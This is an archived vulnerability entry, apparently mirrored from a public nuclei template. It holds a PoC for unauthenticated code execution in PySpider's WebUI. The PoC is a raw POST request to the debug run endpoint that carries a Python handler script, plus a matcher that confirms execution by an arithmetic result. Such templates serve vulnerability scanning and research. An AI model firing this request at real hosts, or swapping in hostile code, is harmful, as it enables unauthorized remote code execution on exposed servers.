---
title: 'pyspider-unauthorized-access: Pyspider Unauthorized Access'
cve: ''
severity: 高危
type: ''
vendor: ''
product: pyspider
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pyspider-unauthorized-access.yaml
biupoc_url: https://poc.biu.life/ti/ShJzSHp8dcwIEU1d1WH4Ifkrh-I5DOmq_B83wa0HLvkRYT0Sj9LWBG19I5HdbjB1uS4mesBvoD0YFY_o58EJQA
references:
- https://github.com/emadshanab/goby-poc/blob/main/PySpider-Unauthorized-Access-RCE.json
- https://s4e.io/tools/pyspider-unauthorized-admin-access
- https://www.sonarsource.com/blog/basic-http-authentication-risk-uncovering-pyspider-vulnerabilities
- https://github.com/sunian19/pyspider-unauthorized-getshell
- https://www.greynoise.io/resources/noiseletter-february-2024
- https://github.com/cqr-cryeye-forks/goby-pocs
- https://drivertom.blogspot.com/2019/06/pyspider-webuipocexp.html
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_134.html
---

# pyspider-unauthorized-access: Pyspider Unauthorized Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ShJzSHp8dcwIEU1d1WH4Ifkrh-I5DOmq_B83wa0HLvkRYT0Sj9LWBG19I5HdbjB1uS4mesBvoD0YFY_o58EJQA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：pyspider
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Pyspider Unauthorized Access

## PoC

```yaml
id: pyspider-unauthorized-access

info:
  name: Pyspider Unauthorized Access
  author: ritikchaddha
  severity: high
  description: Unauthorized Access exists in PySpider which is an open-source web crawling and web scraping framework written in Python.
  reference:
    - https://github.com/ianxtianxt/Pyspider-webui-poc
  metadata:
    max-request: 1
  tags: pyspider,unauth,vuln

http:
  - raw:
      - |
        POST /debug/pyspidervulntest/run HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        webdav_mode=false&script=from+pyspider.libs.base_handler+import+*%0Aclass+Handler(BaseHandler)%3A%0A++++def+on_start(self)%3A%0A++++++++print(str(452345672+%2B+567890765))&task=%7B%0A++%22process%22%3A+%7B%0A++++%22callback%22%3A+%22on_start%22%0A++%7D%2C%0A++%22project%22%3A+%22pyspidervulntest%22%2C%0A++%22taskid%22%3A+%22data%3A%2Con_start%22%2C%0A++%22url%22%3A+%22data%3A%2Con_start%22%0A%7D

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "1020236437"

      - type: status
        status:
          - 200
# digest: 490a004630440220023fbf050b40480e3f02fba12dc34a7fb71952bd3022012ba26098ff7e9a54ab0220366ebcbe646c5fc9e6a57a8942ab436fbff101be88aaa640252ad28b4dcac8b8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pyspider-unauthorized-access-pyspider-unauthorized-access.yaml`](../../pocs/2025/2025_pyspider-unauthorized-access-pyspider-unauthorized-access.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pyspider-unauthorized-access.yaml
- https://github.com/emadshanab/goby-poc/blob/main/PySpider-Unauthorized-Access-RCE.json
- https://s4e.io/tools/pyspider-unauthorized-admin-access
- https://www.sonarsource.com/blog/basic-http-authentication-risk-uncovering-pyspider-vulnerabilities
- https://github.com/sunian19/pyspider-unauthorized-getshell
- https://www.greynoise.io/resources/noiseletter-february-2024
- https://github.com/cqr-cryeye-forks/goby-pocs
- https://drivertom.blogspot.com/2019/06/pyspider-webuipocexp.html
- https://www.hillstonenet.com/subscription-security-services/ips-update-service/3_0_134.html
